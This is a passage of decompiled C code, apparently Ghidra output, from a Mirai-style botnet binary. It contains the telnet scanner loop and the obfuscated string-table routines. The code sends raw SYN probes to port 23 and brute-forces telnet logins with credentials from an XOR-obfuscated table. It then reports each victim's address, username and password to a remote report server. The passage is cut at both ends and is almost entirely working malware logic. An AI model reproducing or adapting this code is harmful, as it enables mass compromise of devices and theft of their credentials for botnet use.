        if ((local_76c & uVar47) != 0) goto LAB_000178e4;
        if (uVar15 < 0x5f) {
          uVar49 = 0;
        }
        if (uVar49 == 0) goto LAB_00018280;
        if (uVar15 != 0xff) goto LAB_000178e4;
        if (uVar42 == 0x36) goto LAB_000182c0;
LAB_00019234:
        if (uVar15 < 0x70 || uVar42 != 0xd) goto LAB_000182c0;
        if (uVar15 < 0x73) goto LAB_000178e4;
LAB_00019250:
        if (uVar42 == 0x4f && uVar15 == 0x79) {
          if (0x7e < (uVar44 - 0x80 & 0xff)) goto LAB_0001926c;
          goto LAB_000178e4;
        }
        if (uVar42 != 0xd4) {
          bVar39 = false;
        }
        if (bVar39) {
          if (0x1e < (uVar44 + 0x20 & 0xff)) goto LAB_00019284;
          goto LAB_000178e4;
        }
        if (uVar42 != 0x59 || uVar15 != 0x22) {
          if (uVar15 < 0xd8 || uVar42 != 0xdb) goto LAB_000182f0;
          if (0xe6 < uVar15) goto LAB_00018314;
          goto LAB_000178e4;
        }
        if (uVar44 == 0x60) goto LAB_000178e4;
LAB_000194e4:
        if (uVar15 < 0xf5 || uVar42 != 0x22) goto LAB_00018314;
        if (uVar15 != 0xff) goto LAB_000178e4;
LAB_000191c8:
        if (uVar42 != 0x78) {
          bVar40 = false;
        }
        if (!bVar40) goto LAB_00018338;
        if (uVar15 < 0x6c) goto LAB_000178e4;
LAB_00018368:
        uVar13 = htonl((uVar14 ^ (uVar14 >> 0x10 | uVar14 << 0x10)) >> 8 & 0xffff00ff ^
                       (uVar14 >> 8 | uVar14 << 0x18));
        iVar7 = DAT_00017884;
        pvVar9 = (void *)(DAT_00017884 + 0x18390);
        *(uint32_t *)(DAT_00017884 + 0x183a0) = uVar13;
        *(undefined2 *)(iVar7 + 0x1839a) = 0;
        uVar4 = checksum_generic(pvVar9,0x14);
        *(undefined2 *)(iVar7 + 0x1839a) = uVar4;
        uVar3 = htons(0x17);
        *(uint16_t *)(iVar7 + 0x183a6) = uVar3;
        *(undefined4 *)(iVar7 + 0x183a8) = *(undefined4 *)(iVar7 + 0x183a0);
        *(undefined2 *)(iVar7 + 0x183b4) = 0;
        uVar3 = htons(0x14);
        uVar4 = checksum_tcpudp(pvVar9,iVar7 + 0x183a4,uVar3);
        *(undefined2 *)(iVar7 + 0x183b4) = uVar4;
        local_614.sa_data._2_4_ = *(undefined4 *)(iVar7 + 0x183a0);
        local_614.sa_data._0_2_ = *(undefined2 *)(iVar7 + 0x183a6);
        local_614.sa_family = 2;
        sendto(*piVar35,pvVar9,0x28,0x4000,&local_614,0x10);
        local_6c0 = local_6c0 + 1;
        local_764 = iVar34;
      } while (local_6c0 < 0x180);
    }
    piVar11 = __errno_location();
    __n = DAT_00017868;
    puVar31 = (undefined4 *)(DAT_00017864 + 0x17374);
    local_780 = 0;
    while( true ) {
      do {
        do {
          *piVar11 = 0;
          sVar12 = recvfrom(*piVar35,&local_614,__n,0x4000,(sockaddr *)0x0,(socklen_t *)0x0);
          uVar3 = local_600;
          if ((sVar12 < 1) || (*piVar11 == 0xb)) goto LAB_00017540;
        } while (((sVar12 < 0x28) ||
                 (((local_604 != *piVar28 || (local_614.sa_data[7] != '\x06')) ||
                  (uVar5 = htons(0x17), uVar3 != uVar5)))) ||
                (((local_5fe != __netshort || ((local_5f3 & 0x12) != 0x12)) ||
                 ((local_5f3 & 5) != 0))));
        uVar13 = ntohl(local_5f8);
        uVar13 = htonl(uVar13 - 1);
      } while (uVar13 != local_614.sa_data._10_4_);
      if (0xff < local_780) break;
      iVar34 = *piVar29 + local_780 * 0x120;
      while (*(int *)(iVar34 + 0xc) != 0) {
        local_780 = local_780 + 1;
        iVar34 = iVar34 + 0x120;
        if (local_780 == 0x100) goto LAB_00017540;
      }
      *(undefined4 *)(iVar34 + 0x10) = local_614.sa_data._10_4_;
      *(uint16_t *)(iVar34 + 0x14) = local_600;
      local_694[0].sa_family = 0;
      local_694[0].sa_data[0] = '\0';
      local_694[0].sa_data[1] = '\0';
      local_694[0].sa_data[2] = '\0';
      local_694[0].sa_data[3] = '\0';
      local_694[0].sa_data[4] = '\0';
      local_694[0].sa_data[5] = '\0';
      local_694[0].sa_data[6] = '\0';
      local_694[0].sa_data[7] = '\0';
      local_694[0].sa_data[8] = '\0';
      local_694[0].sa_data[9] = '\0';
      local_694[0].sa_data[10] = '\0';
      local_694[0].sa_data[0xb] = '\0';
      local_694[0].sa_data[0xc] = '\0';
      local_694[0].sa_data[0xd] = '\0';
      if (*(int *)(iVar34 + 4) != -1) {
        close(*(int *)(iVar34 + 4));
      }
      iVar7 = socket(2,1,0);
      *(int *)(iVar34 + 4) = iVar7;
      if (iVar7 != -1) {
        *(undefined4 *)(iVar34 + 0x18) = 0;
        util_zero(iVar34 + 0x1c,0x100);
        iVar7 = *(int *)(iVar34 + 4);
        uVar14 = fcntl(iVar7,3,0);
        fcntl(iVar7,4,uVar14 | 0x800);
        local_694[0].sa_data._2_4_ = *(undefined4 *)(iVar34 + 0x10);
        local_694[0].sa_data._0_2_ = *(undefined2 *)(iVar34 + 0x14);
        local_694[0].sa_family = 2;
        *(undefined4 *)(iVar34 + 0xc) = 1;
        *(undefined4 *)(iVar34 + 8) = *puVar31;
        connect(*(int *)(iVar34 + 4),local_694,0x10);
      }
    }
LAB_00017540:
    uVar14 = 0;
    memset(local_694,0,0x80);
    memset(&local_614,0,0x80);
    piVar32 = (int *)(DAT_0001786c + 0x17570);
    uVar42 = 0;
    piVar38 = (int *)(DAT_00017870 + 0x17588);
    local_6c0 = 0;
    do {
      iVar34 = *piVar29 + local_6c0 * 0x120;
      if (*(uint *)(iVar34 + 0xc) < 2) {
        if (*(uint *)(iVar34 + 0xc) != 0) {
          uVar15 = *(uint *)(iVar34 + 4);
          if (5 < (uint)(*piVar32 - *(int *)(iVar34 + 8))) goto LAB_000175c4;
          iVar34 = (uVar15 >> 5) * 4;
          if ((int)uVar14 < (int)uVar15) {
            uVar14 = uVar15;
          }
          *(uint *)(local_614.sa_data + iVar34 + -2) =
               *(uint *)(local_614.sa_data + iVar34 + -2) | 1 << (uVar15 & 0x1f);
        }
      }
      else {
        uVar15 = *(uint *)(iVar34 + 4);
        if ((uint)(*piVar38 - *(int *)(iVar34 + 8)) < 0x1f) {
          iVar34 = (uVar15 >> 5) * 4;
          if ((int)uVar42 < (int)uVar15) {
            uVar42 = uVar15;
          }
          *(uint *)(local_694[0].sa_data + iVar34 + -2) =
               *(uint *)(local_694[0].sa_data + iVar34 + -2) | 1 << (uVar15 & 0x1f);
        }
        else {
LAB_000175c4:
          close(uVar15);
          *(undefined4 *)(iVar34 + 4) = 0xffffffff;
          if ((*(uint *)(iVar34 + 0xc) < 3) ||
             (cVar25 = *(char *)(iVar34 + 0x11c) + '\x01', *(char *)(iVar34 + 0x11c) = cVar25,
             cVar25 == '\n')) {
            *(undefined1 *)(iVar34 + 0x11c) = 0;
            *(undefined4 *)(iVar34 + 0xc) = 0;
          }
          else {
            setup_connection_constprop_0(iVar34);
          }
        }
      }
      iVar34 = DAT_00017878;
      local_6c0 = local_6c0 + 1;
    } while (local_6c0 < 0x100);
    if ((int)uVar14 <= (int)uVar42) {
      uVar14 = uVar42;
    }
    local_6b0 = 0;
    local_6ac = 0;
    puVar31 = (undefined4 *)(DAT_00017874 + 0x17648);
    psVar48 = (size_t *)(DAT_00017878 + 0x17664);
    local_6b8 = 1;
    local_6b4 = 0;
    __select_time64(uVar14 + 1,local_694,&local_614,0,&local_6b8);
    uVar8 = __time64(0);
    *(undefined4 *)(DAT_0001787c + 0x176a0) = uVar8;
    local_6c0 = 0;
    do {
      iVar7 = local_6c0;
      iVar36 = *piVar29;
      piVar32 = (int *)(iVar36 + local_6c0 * 0x120);
      uVar14 = piVar32[1];
      if (uVar14 != 0xffffffff) {
        uVar42 = uVar14 >> 5;
        uVar15 = uVar14 & 0x1f;
        if ((*(uint *)(local_614.sa_data + uVar42 * 4 + -2) >> uVar15 & 1) == 0) {
LAB_000176f4:
          if (((*(uint *)(local_694[0].sa_data + uVar42 * 4 + -2) >> uVar15 & 1) != 0) &&
             (piVar32[3] != 0)) {
            iVar7 = piVar32[6];
            piVar38 = piVar32 + 7;
joined_r0x000185e4:
            if (iVar7 == 0x100) {
              memmove(piVar38,piVar32 + 0x17,0xc0);
              piVar32[6] = 0xc0;
            }
            *piVar11 = 0;
            pcVar33 = (char *)((int)piVar38 + piVar32[6]);
            sVar12 = recv(piVar32[1],pcVar33,0x100 - piVar32[6],0x4000);
            if (0 < sVar12) {
              pcVar33 = pcVar33 + -1;
              pcVar16 = pcVar33 + sVar12;
              do {
                pcVar33 = pcVar33 + 1;
                if (*pcVar33 == '\0') {
                  *pcVar33 = 'A';
                }
              } while (pcVar16 != pcVar33);
LAB_00018638:
              piVar32[2] = *(int *)(DAT_00017894 + 0x18644);
              pvVar9 = (void *)(DAT_00017898 + 0x1865c);
              local_780 = piVar32[3];
              pvVar30 = (void *)(DAT_0001789c + 0x1866c);
              piVar32[6] = piVar32[6] + sVar12;
LAB_00018674:
              iVar7 = local_780;
              switch(local_780) {
              case 2:
                iVar37 = piVar32[6];
                if (iVar37 < 1) goto LAB_00018748;
                iVar36 = 0;
                __buf = piVar38;
                do {
                  if (((char)*__buf != -1) ||
                     (piVar22 = (int *)((int)piVar38 + iVar37), piVar22 <= (int *)((int)__buf + 1)))
                  {
LAB_00018da0:
                    if (iVar36 == 0) {
                      if ((iVar37 < 1) || ((char)piVar32[7] == -1)) goto LAB_0001873c;
                      piVar32[3] = 3;
                      goto LAB_00018c64;
                    }
                    break;
                  }
                  cVar25 = *(char *)((int)__buf + 1);
                  piVar18 = (int *)((int)__buf + 2);
                  if (cVar25 == -1) {
                    iVar36 = iVar36 + 2;
                  }
                  else {
                    if (cVar25 == -3) {
                      local_6bc._0_2_ = (short)*puVar31;
                      local_6a4._0_4_ = *psVar48;
                      local_6a4.sa_data._2_4_ = *(in_addr_t *)(iVar34 + 0x17668);
                      local_6a4.sa_data[6] = (char)*(undefined4 *)(iVar34 + 0x1766c);
                      if (piVar22 <= piVar18) {
                        if (iVar36 == 0) {
                          if ((char)piVar32[7] == -1) goto LAB_0001873c;
                          piVar32[3] = 3;
                          goto LAB_00018c60;
                        }
                        iVar37 = piVar32[6];
                        break;
                      }
                      cVar26 = *(char *)((int)__buf + 2);
                      if (cVar26 == '\x1f') {
                        send(piVar32[1],&local_6bc,3,0x4000);
                        send(piVar32[1],&local_6a4,9,0x4000);
                        iVar37 = piVar32[6];
                        piVar18 = (int *)((int)__buf + 3);
                        iVar36 = iVar36 + 3;
                        goto LAB_00018a80;
                      }
                      if ((char)*__buf == -3) {
                        *(char *)__buf = -4;
LAB_00018cf8:
                        cVar25 = *(char *)((int)__buf + 1);
                      }
                      else {
                        if ((char)*__buf != -5) goto LAB_00018cf8;
                        *(char *)__buf = -3;
                        cVar25 = *(char *)((int)__buf + 1);
                      }
                      if (cVar25 != -3) goto LAB_00018ad0;
                      *(char *)((int)__buf + 1) = -4;
                      if (cVar26 != -3) goto LAB_00018ae4;
LAB_00018d14:
                      *(char *)((int)__buf + 2) = -4;
                    }
                    else {
                      if (piVar22 <= piVar18) goto LAB_00018da0;
                      cVar26 = *(char *)((int)__buf + 2);
LAB_00018ad0:
                      if (cVar25 == -5) {
                        *(char *)((int)__buf + 1) = -3;
                      }
                      if (cVar26 == -3) goto LAB_00018d14;
LAB_00018ae4:
                      if (cVar26 == -5) {
                        *(char *)((int)__buf + 2) = -3;
                      }
                    }
                    send(piVar32[1],__buf,3,0x4000);
                    iVar36 = iVar36 + 3;
                    iVar37 = piVar32[6];
                    piVar18 = (int *)((int)__buf + 3);
                  }
LAB_00018a80:
                  __buf = piVar18;
                } while (iVar36 < iVar37);
                piVar32[3] = 3;
                break;
              case 3:
LAB_00018c60:
                iVar37 = piVar32[6];
LAB_00018c64:
                iVar36 = iVar37 + -1;
                if (0 < iVar36) {
                  pbVar23 = (byte *)((int)piVar32 + iVar37 + 0x1b);
                  do {
                    if (((*pbVar23 & 0xfb) == 0x3a) || (*pbVar23 - 0x23 < 3)) {
                      iVar36 = iVar36 + 1;
                      goto LAB_00018ca4;
                    }
                    iVar36 = iVar36 + -1;
                    pbVar23 = pbVar23 + -1;
                  } while (iVar36 != 0);
                }
                table_unlock_val(0x1b);
                table_unlock_val(0x1c);
                uVar8 = table_retrieve_val(0x1b,0);
                uVar20 = table_retrieve_val(0x1c,0);
                iVar36 = util_memsearch(piVar38,piVar32[6],uVar8,4);
                if (iVar36 == -1) {
                  iVar36 = util_memsearch(piVar38,piVar32[6],uVar20,5);
                  if (iVar36 == -1) {
                    table_lock_val(0x1b);
                    table_lock_val(0x1c);
                    iVar7 = 3;
                    local_780 = piVar32[3];
                    goto LAB_00018748;
                  }
                  iVar36 = iVar36 + 5;
                }
                else {
                  iVar36 = iVar36 + 4;
                }
                table_lock_val(0x1b);
                table_lock_val(0x1c);
                if (iVar36 == -1) {
                  iVar7 = 3;
                  local_780 = piVar32[3];
                  goto LAB_00018748;
                }
                if (iVar36 < 1) {
                  local_780 = 3;
LAB_00018730:
                  if (iVar36 == 0) {
LAB_0001873c:
                    iVar7 = local_780;
                    local_780 = piVar32[3];
                    goto LAB_00018748;
                  }
                  iVar37 = piVar32[6];
                }
                else {
LAB_00018ca4:
                  send(piVar32[1],*(void **)*piVar32,(uint)*(byte *)((undefined4 *)*piVar32 + 3),
                       0x4000);
                  send(piVar32[1],(void *)(DAT_00019878 + 0x18cd4),2,0x4000);
                  piVar32[3] = 4;
                  iVar37 = piVar32[6];
                }
                break;
              case 4:
                iVar36 = piVar32[6] + -1;
                if (0 < iVar36) {
                  pbVar23 = (byte *)((int)piVar32 + piVar32[6] + 0x1b);
                  do {
                    bVar27 = *pbVar23;
                    bVar21 = bVar27 & 0xfb;
                    bVar65 = 0x39 < bVar21;
                    if (bVar21 != 0x3a) {
                      bVar65 = bVar27 != 0x23;
                    }
                    if (!bVar65 || (bVar21 == 0x3a || bVar27 == 0x24)) {
                      iVar36 = iVar36 + 1;
                      goto LAB_000188f0;
                    }
                    iVar36 = iVar36 + -1;
                    pbVar23 = pbVar23 + -1;
                  } while (iVar36 != 0);
                }
                table_unlock_val(0x1a);
                uVar8 = table_retrieve_val(0x1a,0);
                iVar37 = util_memsearch(piVar38,piVar32[6],uVar8,7);
                if (iVar37 == -1) {
                  table_lock_val(0x1a);
                  local_780 = piVar32[3];
                }
                else {
                  iVar36 = iVar37 + 7;
                  table_lock_val(0x1a);
                  if (iVar37 != -8) {
                    if (0 < iVar36) {
LAB_000188f0:
                      send(piVar32[1],*(void **)(*piVar32 + 4),(uint)*(byte *)(*piVar32 + 0xd),
                           0x4000);
                      send(piVar32[1],(void *)(DAT_00019868 + 0x18920),2,0x4000);
                      piVar32[3] = 5;
                      iVar37 = piVar32[6];
                      break;
                    }
                    goto LAB_00018730;
                  }
LAB_00018d90:
                  local_780 = piVar32[3];
                }
LAB_00018748:
                if (iVar7 == local_780) goto switchD_0001867c_default;
                goto LAB_00018674;
              case 5:
                iVar7 = piVar32[6];
                iVar36 = iVar7 + -1;
                if (iVar36 < 1) goto joined_r0x000185e4;
                pbVar23 = (byte *)((int)piVar32 + iVar7 + 0x1b);
                while( true ) {
                  if (((*pbVar23 & 0xfb) == 0x3a) || (*pbVar23 - 0x23 < 3)) break;
                  iVar36 = iVar36 + -1;
                  pbVar23 = pbVar23 + -1;
                  if (iVar36 == 0) goto joined_r0x000185e4;
                }
                table_unlock_val(5);
                pvVar17 = (void *)table_retrieve_val(5,&local_6a4);
                send(piVar32[1],pvVar17,local_6a4._0_4_,0x4000);
                send(piVar32[1],(void *)(DAT_00019874 + 0x18c2c),2,0x4000);
                table_lock_val(5);
                iVar36 = iVar36 + 1;
                piVar32[3] = 6;
                iVar37 = piVar32[6];
                break;
              case 6:
                iVar7 = piVar32[6];
                iVar36 = iVar7 + -1;
                if (iVar36 < 1) goto joined_r0x000185e4;
                pbVar23 = (byte *)((int)piVar32 + iVar7 + 0x1b);
                while( true ) {
                  if (((*pbVar23 & 0xfb) == 0x3a) || (*pbVar23 - 0x23 < 3)) break;
                  iVar36 = iVar36 + -1;
                  pbVar23 = pbVar23 + -1;
                  if (iVar36 == 0) goto joined_r0x000185e4;
                }
                table_unlock_val(6);
                pvVar17 = (void *)table_retrieve_val(6,&local_6a4);
                send(piVar32[1],pvVar17,local_6a4._0_4_,0x4000);
                send(piVar32[1],(void *)(DAT_0001986c + 0x189d4),2,0x4000);
                table_lock_val(6);
                iVar36 = iVar36 + 1;
                piVar32[3] = 7;
                iVar37 = piVar32[6];
                break;
              case 7:
                iVar7 = piVar32[6];
                iVar36 = iVar7 + -1;
                if (iVar36 < 1) goto joined_r0x000185e4;
                pbVar23 = (byte *)((int)piVar32 + iVar7 + 0x1b);
                while( true ) {
                  if (((*pbVar23 & 0xfb) == 0x3a) || (*pbVar23 - 0x23 < 3)) break;
                  iVar36 = iVar36 + -1;
                  pbVar23 = pbVar23 + -1;
                  if (iVar36 == 0) goto joined_r0x000185e4;
                }
                table_unlock_val(4);
                pvVar17 = (void *)table_retrieve_val(4,&local_6a4);
                send(piVar32[1],pvVar17,local_6a4._0_4_,0x4000);
                send(piVar32[1],(void *)(DAT_00019870 + 0x18b90),2,0x4000);
                table_lock_val(4);
                iVar36 = iVar36 + 1;
                piVar32[3] = 8;
                iVar37 = piVar32[6];
                break;
              case 8:
                iVar7 = piVar32[6];
                iVar36 = iVar7 + -1;
                if (iVar36 < 1) goto joined_r0x000185e4;
                pbVar23 = (byte *)((int)piVar32 + iVar7 + 0x1b);
                while( true ) {
                  if (((*pbVar23 & 0xfb) == 0x3a) || (*pbVar23 - 0x23 < 3)) break;
                  iVar36 = iVar36 + -1;
                  pbVar23 = pbVar23 + -1;
                  if (iVar36 == 0) goto joined_r0x000185e4;
                }
                table_unlock_val(7);
                pvVar17 = (void *)table_retrieve_val(7,&local_6a4);
                send(piVar32[1],pvVar17,local_6a4._0_4_,0x4000);
                send(piVar32[1],pvVar30,2,0x4000);
                table_lock_val(7);
                iVar36 = iVar36 + 1;
                piVar32[3] = 9;
                iVar37 = piVar32[6];
                break;
              case 9:
                iVar7 = piVar32[6];
                iVar36 = iVar7 + -1;
                if (iVar36 < 1) goto joined_r0x000185e4;
                pbVar23 = (byte *)((int)piVar32 + iVar7 + 0x1b);
                while( true ) {
                  if (((*pbVar23 & 0xfb) == 0x3a) || (*pbVar23 - 0x23 < 3)) break;
                  iVar36 = iVar36 + -1;
                  pbVar23 = pbVar23 + -1;
                  if (iVar36 == 0) goto joined_r0x000185e4;
                }
                table_unlock_val(8);
                pvVar17 = (void *)table_retrieve_val(8,&local_6a4);
                send(piVar32[1],pvVar17,local_6a4._0_4_,0x4000);
                send(piVar32[1],pvVar9,2,0x4000);
                table_lock_val(8);
                iVar36 = iVar36 + 1;
                piVar32[3] = 10;
                iVar37 = piVar32[6];
                break;
              case 10:
                table_unlock_val(10);
                uVar8 = table_retrieve_val(10,&local_6a4);
                iVar36 = util_memsearch(piVar38,piVar32[6],uVar8,local_6a4._0_4_ - 1);
                if (iVar36 == -1) {
                  table_lock_val(10);
                  table_unlock_val(9);
                  uVar8 = table_retrieve_val(9,&local_6a4);
                  iVar36 = util_memsearch(piVar38,piVar32[6],uVar8,local_6a4._0_4_ - 1);
                  table_lock_val(9);
                  if (iVar36 == -1) goto LAB_00018d90;
                  if (iVar36 < 1) goto LAB_00018730;
                  local_6bc = piVar32[4];
                  puVar24 = (undefined4 *)*piVar32;
                  local_6c2 = (undefined2)piVar32[5];
                  _Var6 = fork();
                  if (_Var6 < 1 && _Var6 != -1) {
                    iVar34 = socket(2,1,0);
                    if (iVar34 != -1) {
                      table_unlock_val(2);
                      puVar19 = (undefined1 *)resolv_lookup(DAT_0001987c + 0x18e7c);
                      local_6a4.sa_family = 2;
                      table_retrieve_val(2,0);
                      if (puVar19 == (undefined1 *)0x0) {
                        local_6a4.sa_data._2_4_ = inet_addr((char *)(DAT_00019880 + 0x19130));
                      }
                      else {
                        iVar7 = *(int *)(puVar19 + 4);
                        uVar8 = rand_next();
                        __aeabi_uidivmod(uVar8,*puVar19);
                        local_6a4.sa_data._2_4_ = *(in_addr_t *)(iVar7 + extraout_r1_00 * 4);
                        resolv_entries_free(puVar19);
                      }
                      table_lock_val(2);
                      iVar7 = connect(iVar34,&local_6a4,0x10);
                      if (iVar7 != -1) {
                        send(iVar34,&local_6c3,1,0x4000);
                        send(iVar34,&local_6bc,4,0x4000);
                        send(iVar34,&local_6c2,2,0x4000);
                        send(iVar34,puVar24 + 3,1,0x4000);
                        send(iVar34,(void *)*puVar24,(uint)*(byte *)(puVar24 + 3),0x4000);
                        send(iVar34,(void *)((int)puVar24 + 0xd),1,0x4000);
                        send(iVar34,(void *)puVar24[1],(uint)*(byte *)((int)puVar24 + 0xd),0x4000);
                        close(iVar34);
                        exit(0);
                      }
                      close(iVar34);
                    }
                    exit(0);
                  }
                  close(piVar32[1]);
                  piVar32[1] = -1;
                  piVar32[3] = 0;
                  iVar37 = piVar32[6];
                }
                else {
                  iVar36 = -1;
                  table_lock_val(10);
                  close(piVar32[1]);
                  cVar25 = (char)piVar32[0x47] + '\x01';
                  *(char *)(piVar32 + 0x47) = cVar25;
                  piVar32[1] = -1;
                  if (cVar25 == '\n') {
                    iVar37 = piVar32[6];
                    *(undefined1 *)(piVar32 + 0x47) = 0;
                    piVar32[3] = 0;
                  }
                  else {
                    setup_connection_constprop_0(piVar32);
                    iVar37 = piVar32[6];
                  }
                }
                break;
              default:
                goto switchD_0001867c_default;
              }
              iVar7 = iVar37;
              if (iVar36 <= iVar37) {
                iVar7 = iVar36;
              }
              piVar32[6] = iVar37 - iVar7;
              memmove(piVar38,(char *)((int)piVar38 + iVar7),iVar37 - iVar7);
              local_780 = piVar32[3];
              goto LAB_00018674;
            }
            if (sVar12 == 0) {
              *piVar11 = 0x68;
            }
            else {
              if (sVar12 != -1) goto LAB_00018638;
              if (*piVar11 == 0xb) goto LAB_00017718;
            }
            close(piVar32[1]);
            piVar32[1] = -1;
            bVar27 = (char)piVar32[0x47] + 1;
            *(byte *)(piVar32 + 0x47) = bVar27;
            if (bVar27 < 10) {
              setup_connection_constprop_0(piVar32);
            }
            else {
              *(undefined1 *)(piVar32 + 0x47) = 0;
              piVar32[3] = 0;
            }
          }
          goto LAB_00017718;
        }
        local_6a4.sa_family = 4;
        local_6a4.sa_data[0] = '\0';
        local_6a4.sa_data[1] = '\0';
        local_6bc = 0;
        iVar37 = getsockopt(uVar14,1,4,&local_6bc,(socklen_t *)&local_6a4);
        if (iVar37 == 0 && local_6bc == 0) {
          piVar32[3] = 2;
          uVar8 = rand_next();
          __aeabi_uidivmod(uVar8,*(undefined2 *)(DAT_00017888 + 0x18544));
          if (*(int *)(DAT_0001788c + 0x18554) < 1) {
            iVar37 = 0;
          }
          else {
            iVar37 = *(int *)(DAT_00017890 + 0x1856c);
            iVar46 = 0;
            do {
              if (((uint)*(ushort *)(iVar37 + 8) <= (extraout_r1 & 0xffff)) &&
                 ((extraout_r1 & 0xffff) < (uint)*(ushort *)(iVar37 + 10))) goto LAB_0001859c;
              iVar46 = iVar46 + 1;
              iVar37 = iVar37 + 0x10;
            } while (iVar46 != *(int *)(DAT_0001788c + 0x18554));
            iVar37 = 0;
          }
LAB_0001859c:
          uVar15 = piVar32[1];
          *(int *)(iVar36 + iVar7 * 0x120) = iVar37;
          piVar32[6] = 0;
          uVar42 = uVar15 >> 5;
          uVar15 = uVar15 & 0x1f;
          goto LAB_000176f4;
        }
        close(piVar32[1]);
        *(undefined1 *)(piVar32 + 0x47) = 0;
        piVar32[3] = 0;
        piVar32[1] = -1;
      }
LAB_00017718:
      local_6c0 = local_6c0 + 1;
    } while (local_6c0 < 0x100);
  } while( true );
switchD_0001867c_default:
  if (local_780 == 0) goto LAB_00017718;
  iVar7 = piVar32[6];
  goto joined_r0x000185e4;
}

// ---- toggle_obf @ 0001a19c ----

void toggle_obf(int param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  
  uVar5 = *(undefined4 *)(DAT_0001a240 + 0x1a1b0);
  iVar1 = *(int *)(DAT_0001a244 + 0x1a1bc + DAT_0001a248);
  iVar3 = iVar1 + param_1 * 8;
  if (*(short *)(iVar3 + 4) != 0) {
    iVar2 = 0;
    do {
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)uVar5;
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)((uint)uVar5 >> 8);
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)((uint)uVar5 >> 0x10);
      iVar4 = *(int *)(iVar1 + param_1 * 8);
      *(byte *)(iVar4 + iVar2) = *(byte *)(iVar4 + iVar2) ^ (byte)((uint)uVar5 >> 0x18);
      iVar2 = iVar2 + 1;
    } while (iVar2 < (int)(uint)*(ushort *)(iVar3 + 4));
  }
  return;
}

// ---- table_init @ 0001a24c ----

void table_init(void)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  
  uVar1 = malloc(2);
  iVar2 = DAT_0001a72c;
  util_memcpy(uVar1,DAT_0001a728 + 0x1a274,2);
  iVar2 = *(int *)(iVar2 + 0x1a284 + DAT_0001a730);
  *(undefined2 *)(iVar2 + 0xc) = 2;
  *(undefined4 *)(iVar2 + 8) = uVar1;
  uVar1 = malloc(2);
  iVar3 = DAT_0001a734 + 0x1a2a4;
  iVar4 = DAT_0001a734 + 0x1a2b8;
  util_memcpy(uVar1,DAT_0001a738 + 0x1a2b0,2);
  *(undefined2 *)(iVar2 + 0x14) = 2;
  *(undefined4 *)(iVar2 + 0x10) = uVar1;
  uVar1 = malloc(0x11);
  util_memcpy(uVar1,iVar3,0x11);
  *(undefined4 *)(iVar2 + 0x18) = uVar1;
  *(undefined2 *)(iVar2 + 0x1c) = 0x11;
  uVar1 = malloc(6);
  util_memcpy(uVar1,DAT_0001a73c + 0x1a30c,6);
  *(undefined4 *)(iVar2 + 0x20) = uVar1;
  *(undefined2 *)(iVar2 + 0x24) = 6;
  uVar1 = malloc(7);
  util_memcpy(uVar1,DAT_0001a740 + 0x1a330,7);
  *(undefined2 *)(iVar2 + 0x2c) = 7;
  *(undefined4 *)(iVar2 + 0x28) = uVar1;
  uVar1 = malloc(7);
  util_memcpy(uVar1,DAT_0001a744 + 0x1a354,7);
  *(undefined2 *)(iVar2 + 0x34) = 7;
  *(undefined4 *)(iVar2 + 0x30) = uVar1;
  uVar1 = malloc(3);
  util_memcpy(uVar1,DAT_0001a748 + 0x1a374,3);
  *(undefined4 *)(iVar2 + 0x38) = uVar1;
  *(undefined2 *)(iVar2 + 0x3c) = 3;
  uVar1 = malloc(0x12);
  util_memcpy(uVar1,DAT_0001a74c + 0x1a39c,0x12);
  *(undefined4 *)(iVar2 + 0x40) = uVar1;
  *(undefined2 *)(iVar2 + 0x44) = 0x12;
  uVar1 = malloc(0x17);
  util_memcpy(uVar1,DAT_0001a750 + 0x1a3c4,0x17);
  *(undefined4 *)(iVar2 + 0x48) = uVar1;
  *(undefined2 *)(iVar2 + 0x4c) = 0x17;
  uVar1 = malloc(9);
  util_memcpy(uVar1,DAT_0001a754 + 0x1a3ec,9);
  *(undefined4 *)(iVar2 + 0x50) = uVar1;
  *(undefined2 *)(iVar2 + 0x54) = 9;
  uVar1 = malloc(0x10);
  util_memcpy(uVar1,DAT_0001a758 + 0x1a41c,0x10);
  *(undefined2 *)(iVar2 + 0x5c) = 0x10;
  *(undefined4 *)(iVar2 + 0x58) = uVar1;
  uVar1 = malloc(0x16);
  util_memcpy(uVar1,DAT_0001a75c + 0x1a43c,0x16);
  *(undefined4 *)(iVar2 + 0x60) = uVar1;
  *(undefined2 *)(iVar2 + 100) = 0x16;
  uVar1 = malloc(7);
  util_memcpy(uVar1,DAT_0001a760 + 0x1a468,7);
  *(undefined2 *)(iVar2 + 0x6c) = 7;
  *(undefined4 *)(iVar2 + 0x68) = uVar1;
  uVar1 = malloc(5);
  util_memcpy(uVar1,DAT_0001a764 + 0x1a488,5);
  *(undefined4 *)(iVar2 + 0x70) = uVar1;
  *(undefined2 *)(iVar2 + 0x74) = 5;
  uVar1 = malloc(4);
  util_memcpy(uVar1,DAT_0001a768 + 0x1a4b0,4);
  *(undefined4 *)(iVar2 + 0x78) = uVar1;
  *(undefined2 *)(iVar2 + 0x7c) = 4;
  uVar1 = malloc(6);
  util_memcpy(uVar1,DAT_0001a76c + 0x1a4dc,6);
  *(undefined4 *)(iVar2 + 0x80) = uVar1;
  *(undefined2 *)(iVar2 + 0x84) = 6;
  uVar1 = malloc(0xe);
  util_memcpy(uVar1,DAT_0001a770 + 0x1a4fc,0xe);
  *(undefined4 *)(iVar2 + 0x88) = uVar1;
  *(undefined2 *)(iVar2 + 0x8c) = 0xe;
  uVar1 = malloc(8);
  util_memcpy(uVar1,DAT_0001a774 + 0x1a52c,8);
  *(undefined4 *)(iVar2 + 0xf0) = uVar1;
  *(undefined2 *)(iVar2 + 0xf4) = 8;
  uVar1 = malloc(7);
  util_memcpy(uVar1,DAT_0001a778 + 0x1a550,7);
  *(undefined2 *)(iVar2 + 0xfc) = 7;
  *(undefined4 *)(iVar2 + 0xf8) = uVar1;
  uVar1 = malloc(0x10);
  util_memcpy(uVar1,DAT_0001a77c + 0x1a574,0x10);
  *(undefined2 *)(iVar2 + 0x94) = 0x10;
